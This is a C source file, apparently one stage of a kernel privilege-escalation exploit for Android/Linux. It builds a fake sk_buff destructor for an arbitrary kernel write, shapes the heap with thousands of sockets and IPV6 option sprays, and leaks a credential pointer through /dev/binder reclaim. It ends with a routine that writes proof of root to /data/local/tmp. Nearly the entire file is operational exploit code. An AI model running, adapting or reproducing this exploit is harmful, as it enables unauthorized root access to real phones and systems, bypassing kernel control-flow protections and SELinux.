/*
 * Stage B — CFI-safe arbitrary 32-bit subtract write and root handoff.
 *
 * Included by src/uar.c after the Stage A helpers.  The heap shaping
 * sequence follows the public Ubuntu PoC (guard TCP pairs, 448+560+
 * 640 arm/drain phases, reserved per-CPU guard rings, 4-CPU reclaim
 * spray) with the Stage B reclaim object replaced by an IPV6_RTHDR
 * allocation (kmalloc-512, payload at object +0x40) and the destructor
 * replaced by sock_ofree (KCFI-valid `void (*)(struct sk_buff *)`).
 */

#define GUARD_COUNT            1648U
#define PRE_GUARD_COUNT        1008U
#define FIRST_DRAIN_COUNT      448U
#define RECLAIM_CPU_COUNT      4U
#define RECLAIM_PER_CPU        140U
#define REMOTE_KICK_PER_CPU    65U
#define LOCAL_TAIL_PER_CPU     75U
#define DEFER_SETTLE_US        1000U
#define SPRAY_PER_CPU          1024U
#define SPRAY_TOTAL            (RECLAIM_CPU_COUNT * SPRAY_PER_CPU)
#define RTHDR_OPTLEN           448

#include <stdarg.h>

static void sb_log(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    fflush(stdout);
    fsync(1);
}

static unsigned int g_sb_slot = 0U;
static unsigned int g_sb_timing = 0U;

struct guard_pair {
    int tx;
    int rx;
};

struct stage_b {
    struct guard_pair *guards;
    unsigned int pairs_made;
    int listener;
    int *drain_fds;
    unsigned int drain_total;
    int *spare_fds;
    unsigned int spare_total;
    int *spray_fds;
    unsigned int spray_total;
    unsigned int pre_armed;
    struct race_result race;
    unsigned char srh[RTHDR_OPTLEN];
    uint64_t slide;
};

/* Optional pre-purge verifier (installed once an arbitrary kernel read is
 * available).  Called after the reclaim spray and before the destructive
 * purge: returns 1 when the stale RB node is confirmed to hold the fake
 * sk_buff, 0 on a reclaim miss (victim is abandoned without purging so
 * the attempt can be retried safely), -1 on a fatal verifier failure. */
static int (*g_sb_prepurge)(struct stage_b *st, uint64_t target,
                            uint32_t delta);

static void srh_put_u32(unsigned char *p, size_t off, uint32_t v)
{
    memcpy(p + off, &v, sizeof(v));
}

static void srh_put_u64(unsigned char *p, size_t off, uint64_t v)
{
    memcpy(p + off, &v, sizeof(v));
}

/* Build the 448-byte option buffer carrying the fake skb2 in the
 * persistent ipv6_txoptions layout (offsets come from the kernel
 * profile):
 *   object +txopt_size .. +txopt_size+447 = this buffer;
 *   fake skb2 at object +fclones_skb2_off -> buffer +(skb2 - txopt);
 *   fclone_ref at object +fclones_ref_off -> buffer +(ref - txopt). */
static void build_fake_srh(unsigned char buf[RTHDR_OPTLEN], uint64_t slide,
                           uint64_t target, uint32_t delta)
{
    unsigned char *f;
    unsigned int fake_off = g_prof.fclones_skb2_off - g_prof.txopt_size;
    unsigned int fref_off = g_prof.fclones_ref_off - g_prof.txopt_size;
    uint64_t sk = target - g_prof.sk_omem_alloc_off;

    memset(buf, 0, RTHDR_OPTLEN);
    /* cmsg stream for IPV6_2292PKTOPTIONS (single 0x200 kmalloc-512):
     *   cmsg 1: IPV6_PKTINFO, cmsg_len=36 (aligned 40)
     *   cmsg 2: ignored level 0, cmsg_len=408 -> consumes the rest
     * payload bytes 56..447 are arbitrary. */
    srh_put_u64(buf, 0, 36);            /* cmsg_len */
    srh_put_u32(buf, 8, IPPROTO_IPV6);  /* cmsg_level */
    srh_put_u32(buf, 12, IPV6_PKTINFO); /* cmsg_type */
    /* in6_pktinfo @16: :: + ifindex 0 */
    srh_put_u64(buf, 40, 408);          /* cmsg 2 len */
    srh_put_u32(buf, 48, 0);            /* cmsg_level 0 (ignored) */
    srh_put_u32(buf, 52, 0);            /* cmsg_type */

    f = buf + fake_off;
    srh_put_u64(f, 0x00, 3); /* rbnode parent_color = 3 (root, black) */
    srh_put_u64(f, g_prof.skb_sk_off, sk); /* sk = target - omem_off */
    /* _skb_refdst, _nfct, active_extensions and head stay 0 (zeroed
     * buffer): skb_release_data is skipped. */
    srh_put_u64(f, g_prof.skb_destructor_off,
                g_prof.sym_sock_ofree + slide); /* destructor */
    f[g_prof.skb_fclone_byte_off] = 0x08; /* fclone=2 (CLONE) << 2 */
    srh_put_u32(f, g_prof.skb_truesize_off, delta); /* truesize */
    srh_put_u32(f, g_prof.skb_users_off, 1);        /* users */
    /* fclone_ref = 2 so kfree_skbmem clone path only decrements */
    srh_put_u32(buf, fref_off, 2);
}

static long slab_free_of(const char *cache)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[512];
    long active = -1, num = -1;

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f)) {
        char name[128];
        long a, n;

        if (sscanf(line, "%127s %ld %ld", name, &a, &n) != 3)
            continue;
        if (strcmp(name, cache) == 0) {
            active = a;
            num = n;
            break;
        }
    }
    fclose(f);
    if (active < 0)
        return -1;
    return num > active ? num - active : 0;
}

static long slab_free_k512(void)
{
    return slab_free_of("kmalloc-512");
}

static int make_block_listener_v4(struct sockaddr_in *out)
{
    struct sockaddr_in addr;
    socklen_t len = sizeof(addr);
    int fd, one = 1;

    fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -errno;
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0)
        goto fail;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0 ||
        listen(fd, 128) != 0 ||
        getsockname(fd, (struct sockaddr *)out, &len) != 0)
        goto fail;
    return fd;
fail: {
        int e = errno;

        close(fd);
        return -e;
    }
}

static int guard_establish(struct stage_b *st, const struct sockaddr_in *addr,
                           unsigned int index)
{
    struct guard_pair *p = &st->guards[index];
    int err;

    p->tx = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (p->tx < 0)
        return errno;
    err = set_int_opt(p->tx, IPPROTO_TCP, TCP_NODELAY, 1);
    if (err)
        return err;
    if (connect(p->tx, (const struct sockaddr *)addr, sizeof(*addr)) != 0)
        return errno;
    p->rx = accept4(st->listener, NULL, NULL, SOCK_CLOEXEC);
    if (p->rx < 0)
        return errno;
    err = set_int_opt(p->rx, IPPROTO_TCP, TCP_NODELAY, 1);
    if (err)
        return err;
    st->pairs_made++;
    return 0;
}

static int wait_guards_held(struct stage_b *st, unsigned int first,
                            unsigned int end)
{
    uint64_t deadline = after_ms(5000U);

    for (;;) {
        unsigned int i, remaining = 0;

        for (i = first; i < end; i++) {
            struct tcp_info info;
            socklen_t len = sizeof(info);
            int queued = 0;

            if (ioctl(st->guards[i].rx, FIONREAD, &queued) != 0)
                return errno;
            memset(&info, 0, sizeof(info));
            if (getsockopt(st->guards[i].tx, IPPROTO_TCP, TCP_INFO, &info,
                           &len) != 0)
                return errno;
            if (!(queued == 1 && info.tcpi_unacked == 0U))
                remaining++;
        }
        if (!remaining)
            return 0;
        if (g_interrupted || now_ns() >= deadline)
            return ETIMEDOUT;
        sched_yield();
    }
}

static int arm_guards(struct stage_b *st, unsigned int first, unsigned int end)
{
    unsigned int i;

    for (i = first; i < end; i++) {
        unsigned char byte = (unsigned char)i;
        int err = send_exact_once(st->guards[i].tx, &byte, 1);

        if (err)
            return err;
    }
    return wait_guards_held(st, first, end);
}

static int drain_guard(struct guard_pair *p)
{
    uint64_t deadline = after_ms(2000U);
    unsigned char byte;

    for (;;) {
        ssize_t n = recv(p->rx, &byte, 1, MSG_DONTWAIT);

        if (n == 1)
            return 0;
        if (n < 0 && (errno == EINTR || errno == EAGAIN ||
                      errno == EWOULDBLOCK)) {
            if (g_interrupted || now_ns() >= deadline)
                return ETIMEDOUT;
            sched_yield();
            continue;
        }
        return n < 0 ? errno : ECONNRESET;
    }
}

static int drain_range(struct stage_b *st, unsigned int first, unsigned int end)
{
    unsigned int i;

    for (i = first; i < end; i++) {
        int err = drain_guard(&st->guards[i]);

        if (err)
            return err;
    }
    return 0;
}

static int drain_range_rev(struct stage_b *st, unsigned int first,
                           unsigned int end)
{
    unsigned int i;

    for (i = end; i > first; i--) {
        int err = drain_guard(&st->guards[i - 1U]);

        if (err)
            return err;
    }
    return 0;
}

static int reclaim_reserved_guards(struct stage_b *st,
                                   const int cpus[RECLAIM_CPU_COUNT])
{
    unsigned int i;
    int err;

    for (i = 0; i < RECLAIM_CPU_COUNT; i++) {
        unsigned int first = PRE_GUARD_COUNT - (i + 1U) * RECLAIM_PER_CPU;
        unsigned int end = first + RECLAIM_PER_CPU;
        unsigned int remote_first = end - REMOTE_KICK_PER_CPU;
        unsigned int donor = (i + 1U) % RECLAIM_CPU_COUNT;

        err = pin_cpu(cpus[donor]);
        if (err)
            return err;
        err = drain_range_rev(st, remote_first, end);
        if (err)
            return err;
    }
    usleep(DEFER_SETTLE_US);
    for (i = 0; i < RECLAIM_CPU_COUNT; i++) {
        unsigned int first = PRE_GUARD_COUNT - (i + 1U) * RECLAIM_PER_CPU;
        unsigned int end = first + LOCAL_TAIL_PER_CPU;

        err = pin_cpu(cpus[i]);
        if (err)
            return err;
        err = drain_range_rev(st, first, end);
        if (err)
            return err;
    }
    return 0;
}

static void close_guard_pairs(struct stage_b *st)
{
    struct linger ab = { .l_onoff = 1, .l_linger = 0 };
    unsigned int i;

    for (i = 0; i < st->pairs_made; i++) {
        if (st->guards[i].tx >= 0) {
            setsockopt(st->guards[i].tx, SOL_SOCKET, SO_LINGER, &ab,
                       sizeof(ab));
            close(st->guards[i].tx);
            st->guards[i].tx = -1;
        }
        if (st->guards[i].rx >= 0) {
            setsockopt(st->guards[i].rx, SOL_SOCKET, SO_LINGER, &ab,
                       sizeof(ab));
            close(st->guards[i].rx);
            st->guards[i].rx = -1;
        }
    }
    if (st->listener >= 0) {
        close(st->listener);
        st->listener = -1;
    }
}

static void close_fd_array(int **fds, unsigned int *count)
{
    unsigned int i;

    if (!*fds)
        return;
    for (i = 0; i < *count; i++) {
        if ((*fds)[i] >= 0) {
            close((*fds)[i]);
            (*fds)[i] = -1;
        }
    }
    free(*fds);
    *fds = NULL;
    *count = 0;
}

static int build_socket_array(int **out, unsigned int count)
{
    unsigned int i;
    int *fds = calloc(count, sizeof(int));

    if (!fds)
        return ENOMEM;
    for (i = 0; i < count; i++) {
        fds[i] = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (fds[i] < 0) {
            int e = errno;

            while (i-- > 0)
                close(fds[i]);
            free(fds);
            return e;
        }
    }
    *out = fds;
    return 0;
}

static int apply_rthdr(int fd, const unsigned char buf[RTHDR_OPTLEN])
{
    if (setsockopt(fd, IPPROTO_IPV6, IPV6_2292PKTOPTIONS, buf,
                   RTHDR_OPTLEN) != 0)
        return errno;
    return 0;
}

/* Cleanup after a gate miss (no hazardous root).  Mirrors the PoC's
 * safe-miss path: drain the armed guard groups, close everything. */
static void stage_b_cleanup_miss(struct stage_b *st,
                                 const int cpus[RECLAIM_CPU_COUNT])
{
    if (st->pre_armed) {
        pin_cpu(cpus[0]);
        (void)drain_range(st, 0, FIRST_DRAIN_COUNT);
        (void)reclaim_reserved_guards(st, cpus);
    }
    close_guard_pairs(st);
    free(st->guards);
    st->guards = NULL;
    close_fd_array(&st->drain_fds, &st->drain_total);
    close_fd_array(&st->spare_fds, &st->spare_total);
    close_fd_array(&st->spray_fds, &st->spray_total);
}

/* One Stage B attempt.  Returns 1 if the stale purge was triggered (one
 * 32-bit subtract write performed), 0 on a safe gate miss, -1 fatal. */
static int run_stage_b_once(struct stage_b *st, uint64_t slide,
                            uint64_t target, uint32_t delta,
                            const struct sock_filter *filter,
                            const int cpus[RECLAIM_CPU_COUNT],
                            unsigned int port_slot, unsigned int delay_us,
                            uint64_t lead_ns, uint64_t q_lag_ns,
                            uint64_t v_lag_ns)
{
    struct race_cfg cfg;
    struct sockaddr_in gaddr;
    struct sockaddr unspec;
    struct linger ab = { .l_onoff = 1, .l_linger = 0 };
    long free_est;
    unsigned int drain_count, i;
    int err;

    memset(st, 0, sizeof(*st));
    st->listener = -1;
    st->race.victim_fd = -1;
    st->race.q_fd = -1;
    st->race.old_fd = -1;
    st->slide = slide;
    build_fake_srh(st->srh, slide, target, delta);

    err = pin_cpu(cpus[0]);
    if (err)
        return -1;

    /* Pre-drain: exhaust the existing free kmalloc-512 objects so the
     * post-free spray must ask the buddy allocator for new slabs. */
    free_est = slab_free_k512();
    if (free_est < 0)
        free_est = 0;
    drain_count = (unsigned int)(free_est + 1024);
    if (drain_count > 20000U)
        drain_count = 20000U;
    st->drain_total = drain_count;
    err = build_socket_array(&st->drain_fds, drain_count);
    if (err) {
        fprintf(stderr, "[!] predrain sockets: %s\n", strerror(err));
        return -1;
    }
    st->spray_total = SPRAY_TOTAL;
    err = build_socket_array(&st->spray_fds, SPRAY_TOTAL);
    if (err) {
        fprintf(stderr, "[!] spray sockets: %s\n", strerror(err));
        stage_b_cleanup_miss(st, cpus);
        return -1;
    }
    st->spare_total = 1024U;
    err = build_socket_array(&st->spare_fds, st->spare_total);
    if (err) {
        fprintf(stderr, "[!] spare sockets: %s\n", strerror(err));
        stage_b_cleanup_miss(st, cpus);
        return -1;
    }
    for (i = 0; i < drain_count; i++) {
        err = apply_rthdr(st->drain_fds[i], st->srh);
        if (err) {
            fprintf(stderr, "[!] predrain opt %u: %s\n", i, strerror(err));
            stage_b_cleanup_miss(st, cpus);
            return -1;
        }
    }
    sb_log("[*] SB predrain=%u (free_est=%ld) spray=%u\n", drain_count,
           free_est, SPRAY_TOTAL);

    /* Guard pairs: 1648 TCP connections holding 1 byte. */
    st->listener = make_block_listener_v4(&gaddr);
    if (st->listener < 0) {
        fprintf(stderr, "[!] guard listener: %s\n",
                strerror(-st->listener));
        stage_b_cleanup_miss(st, cpus);
        return -1;
    }
    st->guards = calloc(GUARD_COUNT, sizeof(*st->guards));
    if (!st->guards) {
        stage_b_cleanup_miss(st, cpus);
        return -1;
    }
    for (i = 0; i < GUARD_COUNT; i++) {
        st->guards[i].tx = -1;
        st->guards[i].rx = -1;
    }
    for (i = 0; i < GUARD_COUNT; i++) {
        err = guard_establish(st, &gaddr, i);
        if (err) {
            fprintf(stderr, "[!] guard pair %u: %s\n", i, strerror(err));
            stage_b_cleanup_miss(st, cpus);
            return -1;
        }
    }
    sb_log("[*] SB guards=%u\n", GUARD_COUNT);
    err = pin_cpu(cpus[0]);
    if (err)
        goto fatal;
    err = arm_guards(st, 0, FIRST_DRAIN_COUNT);
    if (err) {
        fprintf(stderr, "[!] arm prime guards: %s\n", strerror(err));
        stage_b_cleanup_miss(st, cpus);
        return -1;
    }
    for (i = 0; i < RECLAIM_CPU_COUNT; i++) {
        unsigned int first = PRE_GUARD_COUNT - (i + 1U) * RECLAIM_PER_CPU;
        unsigned int end = first + RECLAIM_PER_CPU;

        err = pin_cpu(cpus[i]);
        if (err)
            goto fatal;
        err = arm_guards(st, first, end);
        if (err) {
            fprintf(stderr, "[!] arm reserved guards %u: %s\n", i,
                    strerror(err));
            stage_b_cleanup_miss(st, cpus);
            return -1;
        }
    }
    st->pre_armed = 1;
    {
        long fr = slab_free_k512();
        long fr0 = fr;
        unsigned int used = 0;

        while (fr > 32 && used < st->spare_total) {
            err = apply_rthdr(st->spare_fds[used], st->srh);
            if (err)
                break;
            used++;
            if ((used & 63U) == 0)
                fr = slab_free_k512();
        }
        sb_log("[*] SB pre-armed topup=%u free %ld -> %ld\n", used, fr0,
               slab_free_k512());
    }

    memset(&cfg, 0, sizeof(cfg));
    cfg.attempts = 1;
    cfg.delay_us = delay_us;
    cfg.lead_ns = lead_ns;
    cfg.q_lag_ns = q_lag_ns;
    cfg.v_lag_ns = v_lag_ns;
    cfg.port_offset = (uint16_t)(port_slot * 32U);
    err = run_race(&cfg, filter, cpus[3], cpus[2], cpus[1], cpus[0],
                   &st->race);
    if (err) {
        stage_b_cleanup_miss(st, cpus);
        return 0;
    }
    if (!st->race.hazardous) {
        stage_b_cleanup_miss(st, cpus);
        return 0;
    }

    /* Hazardous root acquired: replicate the PoC's reclaim order. */
    err = pin_cpu(cpus[0]);
    if (err)
        goto fatal;
    err = arm_guards(st, PRE_GUARD_COUNT, GUARD_COUNT);
    if (err)
        goto fatal;
    err = drain_range(st, 0, FIRST_DRAIN_COUNT);
    if (err)
        goto fatal;
    if (setsockopt(st->race.q_fd, SOL_SOCKET, SO_LINGER, &ab,
                   sizeof(ab)) != 0)
        goto fatal;
    close(st->race.q_fd);
    st->race.q_fd = -1;
    err = drain_range_rev(st, PRE_GUARD_COUNT, GUARD_COUNT);
    if (err)
        goto fatal;
    err = reclaim_reserved_guards(st, cpus);
    if (err)
        goto fatal;

    /* Spray 4 x 308 fake-content kmalloc-512 objects on the reclaim CPUs. */
    for (i = 0; i < RECLAIM_CPU_COUNT; i++) {
        unsigned int j, base = i * SPRAY_PER_CPU;

        err = pin_cpu(cpus[i]);
        if (err)
            goto fatal;
        for (j = 0; j < SPRAY_PER_CPU; j++) {
            err = apply_rthdr(st->spray_fds[base + j], st->srh);
            if (err)
                goto fatal;
        }
    }

    if (g_sb_prepurge) {
        int vr = g_sb_prepurge(st, target, delta);

        if (vr == 0) {
            sb_log("[*] SB verify miss; abandoning victim without purge\n");
            close_guard_pairs(st);
            free(st->guards);
            st->guards = NULL;
            close_fd_array(&st->drain_fds, &st->drain_total);
            close_fd_array(&st->spare_fds, &st->spare_total);
            close_fd_array(&st->spray_fds, &st->spray_total);
            return 0;
        }
        if (vr < 0)
            goto fatal;
    }
    sb_log("[*] SB sprayed free_after=%ld; triggering purge\n",
           slab_free_k512());
    /* Trigger: second purge of the stale tree calls the fake destructor. */
    memset(&unspec, 0, sizeof(unspec));
    unspec.sa_family = AF_UNSPEC;
    if (connect(st->race.victim_fd, &unspec, sizeof(unspec)) != 0)
        goto fatal;
    sb_log("[*] SB write triggered\n");

    /* One 32-bit subtract performed.  Close the non-hazardous helpers;
     * keep the victim/old descriptors (few per round) open. */
    close_guard_pairs(st);
    free(st->guards);
    st->guards = NULL;
    close_fd_array(&st->drain_fds, &st->drain_total);
    close_fd_array(&st->spare_fds, &st->spare_total);
    close_fd_array(&st->spray_fds, &st->spray_total);
    return 1;

fatal:
    fprintf(stderr, "[!] stage B failed in hazardous state; parking\n");
    fflush(stderr);
    for (;;)
        pause();
}

/* Warm-up heap prime: allocate and drain the 1648 guard pairs without a
 * race, mirroring the PoC's prime_only exploit stage that runs before the
 * final stages. */
static void prime_stage(const int cpus[RECLAIM_CPU_COUNT])
{
    struct stage_b st;
    struct sockaddr_in gaddr;
    unsigned int i;
    int err;

    memset(&st, 0, sizeof(st));
    st.listener = -1;
    err = pin_cpu(cpus[0]);
    if (err)
        return;
    st.listener = make_block_listener_v4(&gaddr);
    if (st.listener < 0)
        return;
    st.guards = calloc(GUARD_COUNT, sizeof(*st.guards));
    if (!st.guards) {
        close(st.listener);
        return;
    }
    for (i = 0; i < GUARD_COUNT; i++) {
        st.guards[i].tx = -1;
        st.guards[i].rx = -1;
    }
    for (i = 0; i < GUARD_COUNT; i++) {
        if (guard_establish(&st, &gaddr, i) != 0) {
            close_guard_pairs(&st);
            free(st.guards);
            return;
        }
    }
    pin_cpu(cpus[0]);
    if (arm_guards(&st, 0, FIRST_DRAIN_COUNT) != 0) {
        close_guard_pairs(&st);
        free(st.guards);
        return;
    }
    for (i = 0; i < RECLAIM_CPU_COUNT; i++) {
        unsigned int first = PRE_GUARD_COUNT - (i + 1U) * RECLAIM_PER_CPU;
        unsigned int end = first + RECLAIM_PER_CPU;

        pin_cpu(cpus[i]);
        if (arm_guards(&st, first, end) != 0) {
            close_guard_pairs(&st);
            free(st.guards);
            return;
        }
    }
    st.pre_armed = 1;
    pin_cpu(cpus[0]);
    (void)drain_range(&st, 0, FIRST_DRAIN_COUNT);
    (void)reclaim_reserved_guards(&st, cpus);
    close_guard_pairs(&st);
    free(st.guards);
    sb_log("[*] SB prime done\n");
}

/* ------------------------------------------------------- cred leak stage */

/* Cred leak reclaim: open /dev/binder many times.  binder_open() does
 * kzalloc(sizeof(struct binder_proc)=648) -> kmalloc-1k (order-3 slab,
 * 32 x 1024) and stores proc->cred = get_cred(filp->f_cred) at object
 * offset 0x50.  B starts at the freed page fragment offset 0x50, so the
 * cred pointer of slab object k is at B[1024*k]. */
static bool run_cred_leak_stage(struct leak_stage *st,
                                const struct race_cfg *base,
                                const struct sock_filter *filter,
                                int old_cpu, int morph_cpu, int v_cpu,
                                int q_cpu, uint64_t *cred_out)
{
    struct race_cfg cfg = *base;
    struct sockaddr unspec;
    struct linger abort_l = { .l_onoff = 1, .l_linger = 0 };
    unsigned char *peek = NULL;
    int *bfds = NULL;
    unsigned int want, made = 0, aux_ooo = 0, unacked = UINT_MAX, i;
    long fk1_free = -1;
    int err, queued = 0, t_err;
    ssize_t got;
    uint64_t cred = 0;
    unsigned int votes = 0;

    memset(st, 0, sizeof(*st));
    st->aux.tx = -1;
    st->aux.rx = -1;
    st->race.victim_fd = -1;
    st->race.q_fd = -1;
    st->race.old_fd = -1;
    memset(&unspec, 0, sizeof(unspec));
    unspec.sa_family = AF_UNSPEC;
    st->arg.pair = &st->aux;
    st->arg.cpu = q_cpu;
    st->arg.b_len = CRED_B_LEN;
    st->arg.l_len = CRED_L_LEN;
    atomic_init(&st->arg.ready, 0);
    atomic_init(&st->arg.phase, 0);
    atomic_init(&st->arg.b_done, 0);
    atomic_init(&st->arg.release, 0);
    atomic_init(&st->arg.error, 0);

    cfg.attempts = 1;
    err = make_aux_pair(filter, &st->aux);
    if (err) {
        fprintf(stderr, "[!] cred aux pair: %s\n", strerror(err));
        return false;
    }
    t_err = pthread_create(&st->aux_tid, NULL, aux_thread, &st->arg);
    if (t_err) {
        fprintf(stderr, "[!] cred aux thread: %s\n", strerror(t_err));
        close(st->aux.tx);
        close(st->aux.rx);
        return false;
    }
    st->aux_started = true;
    if (!wait_word(&st->arg.ready, after_ms(BARRIER_TIMEOUT_MS)) ||
        atomic_load_explicit(&st->arg.error, memory_order_acquire) != 0) {
        cleanup_leak_miss(st);
        return false;
    }
    if (ioctl(st->aux.rx, FIONREAD, &queued) != 0 || queued != 0) {
        cleanup_leak_miss(st);
        return false;
    }
    err = run_race(&cfg, filter, old_cpu, morph_cpu, v_cpu, q_cpu,
                   &st->race);
    if (err || !st->race.hazardous) {
        cleanup_leak_miss(st);
        return false;
    }

    err = pin_cpu(q_cpu);
    if (err)
        goto quarantine;
    if (setsockopt(st->race.q_fd, SOL_SOCKET, SO_LINGER, &abort_l,
                   sizeof(abort_l)) != 0)
        goto quarantine;
    close(st->race.q_fd);
    st->race.q_fd = -1;
    atomic_store_explicit(&st->arg.phase, 1, memory_order_release);
    futex_wake_word(&st->arg.phase);
    (void)sched_yield();
    if (!wait_word(&st->arg.b_done, after_ms(BARRIER_TIMEOUT_MS)) ||
        atomic_load_explicit(&st->arg.error, memory_order_acquire) != 0)
        goto quarantine;
    if (connect(st->race.victim_fd, &unspec, sizeof(unspec)) != 0)
        goto quarantine;

    atomic_store_explicit(&st->arg.release, 1, memory_order_release);
    futex_wake_word(&st->arg.release);
    t_err = pthread_join(st->aux_tid, NULL);
    if (t_err)
        goto quarantine;
    st->aux_joined = true;

    read_ooo_packets(st->aux.rx, &aux_ooo);
    err = detach_filter(st->aux.rx);
    if (err)
        goto quarantine;
    err = wait_queued(st->aux.rx, (int)(CRED_L_LEN + CRED_B_LEN),
                      after_ms(RETRANSMIT_TIMEOUT_MS));
    if (err)
        goto quarantine;
    err = set_int_opt(st->aux.rx, IPPROTO_IP, 21 /* IP_MINTTL */, 200);
    if (err)
        goto quarantine;
    err = consume_exact(st->aux.rx, CRED_L_LEN);
    if (err)
        goto quarantine;
    err = wait_all_acked(st->aux.tx, after_ms(BARRIER_TIMEOUT_MS),
                         &unacked);
    if (err)
        goto quarantine;

    /* The B tx skb still shares the page frag dataref until its ACK is
     * processed (wait_all_acked); only now is the order-3 page actually
     * returned to the buddy allocator.  Spray binder_proc (kmalloc-1k,
     * order-3) to reclaim it. */
    {
        long fk1 = slab_free_of("kmalloc-1k");

        want = (fk1 > 0 ? (unsigned int)fk1 : 0U) + 2048U;
        if (want > 8000U)
            want = 8000U;
        fk1_free = fk1;
    }
    bfds = calloc(want, sizeof(int));
    if (!bfds)
        goto quarantine;
    pin_cpu(q_cpu);
    for (made = 0; made < want; made++) {
        int bfd = open("/dev/binder", O_RDONLY | O_CLOEXEC);

        if (bfd < 0)
            break;
        bfds[made] = bfd;
    }

    peek = malloc(CRED_B_LEN);
    if (!peek)
        goto quarantine;
    memset(peek, 0, CRED_B_LEN);
    got = recv(st->aux.rx, peek, CRED_B_LEN, MSG_PEEK | MSG_DONTWAIT);
    {
        /* The peek starts at page offset CRED_L_LEN (the L payload).  A
         * binder_proc object at page offset 0 shows its fields at
         * binder_*_off - CRED_L_LEN; profile_geometry_check() verified
         * they fit inside the CRED_B_LEN peek:
         *   pid (u32)             == getpid() for our binder_proc
         *   proc->cred ptr
         *   freeze_wait.list self pointers (== &obj->binder_self_off) */
        long pid_off = (long)g_prof.binder_pid_off - (long)CRED_L_LEN;
        long cred_off = (long)g_prof.binder_cred_off - (long)CRED_L_LEN;
        long self_off = (long)g_prof.binder_self_off - (long)CRED_L_LEN;
        long need = self_off + 16;

        if (got >= need) {
            uint32_t pid;
            uint64_t cp, self1, self2, obj;

            memcpy(&pid, peek + pid_off, 4);
            memcpy(&cp, peek + cred_off, 8);
            memcpy(&self1, peek + self_off, 8);
            memcpy(&self2, peek + self_off + 8, 8);
            obj = self1 - g_prof.binder_self_off;
            if (pid == (uint32_t)getpid() && self1 == self2 &&
                self1 >= g_prof.heap_va_min &&
                self1 < g_prof.heap_va_max && (self1 & 7U) == 0 &&
                (obj & (g_prof.binder_obj_align - 1U)) == 0 &&
                cp >= g_prof.heap_va_min && cp < g_prof.heap_va_max &&
                (cp & 7U) == 0) {
                cred = cp;
                votes = 1;
            }
            sb_log("[*] cred leak peek=%zd pid=%u(mine=%d) cred=%#" PRIx64
                   " self=%#" PRIx64 "/%#" PRIx64
                   " ok=%u (k1_free=%ld binder=%u/%u)\n",
                   got, pid, (int)getpid(), cp, self1, self2, votes,
                   fk1_free, made, want);
        } else {
            sb_log("[*] cred leak peek=%zd short (k1_free=%ld binder=%u/%u)\n",
                   got, fk1_free, made, want);
        }
    }
    for (i = 0; i < made; i++)
        close(bfds[i]);
    free(bfds);
    if (votes >= 1 && cred) {
        *cred_out = cred;
        free(peek);
        return true;
    }
    free(peek);
    return false;

quarantine:
    fprintf(stderr, "[!] cred leak in hazardous state; parking\n");
    fflush(stderr);
    for (;;)
        pause();
}

/* ------------------------------------------------------- root handoff */

static void write_root_proof(void)
{
    char buf[512];
    int fd, en = -1, n;
    FILE *f;
    char line[256];

    n = snprintf(buf, sizeof(buf), "root_proof\nuid=%d euid=%d gid=%d egid=%d\n",
                 (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid());
    fd = open("/data/local/tmp/root_proof",
              O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd < 0) {
        printf("PROOF_WRITE_FAIL errno=%d\n", errno);
        return;
    }
    (void)!write(fd, buf, (size_t)n);
    f = fopen("/proc/self/status", "r");
    if (f) {
        while (fgets(line, sizeof(line), f)) {
            if (!strncmp(line, "Uid:", 4) || !strncmp(line, "Gid:", 4) ||
                !strncmp(line, "CapEff:", 7))
                (void)!write(fd, line, strlen(line));
        }
        fclose(f);
    }
    f = fopen("/sys/fs/selinux/enforce", "r");
    if (f) {
        if (fscanf(f, "%d", &en) == 1) {
            n = snprintf(line, sizeof(line), "enforce=%d\n", en);
            (void)!write(fd, line, (size_t)n);
        }
        fclose(f);
    }
    close(fd);
    chmod("/data/local/tmp/root_proof", 0666);
}
